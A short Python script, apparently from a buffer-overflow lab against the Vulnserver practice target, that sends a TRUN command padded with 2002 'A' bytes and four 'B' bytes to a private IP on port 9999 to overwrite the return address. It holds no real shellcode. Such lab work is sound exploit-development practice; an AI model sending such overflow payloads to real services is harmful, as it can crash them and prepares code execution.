#!/usr/bin/env python3

import socket
import sys

shellcode = b"A" * 2002 + b"B" * 4

try:
    ip_address = "192.168.93.34"
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    connect = s.connect((ip_address, 9999))
    s.send((b'TRUN /.:/' + shellcode))
    print("Fuzzing with TRUN command %s bytes" % str(len(shellcode)))
    s.close()
except Exception as e:
    print("Error connecting to server:", e)
    sys.exit()
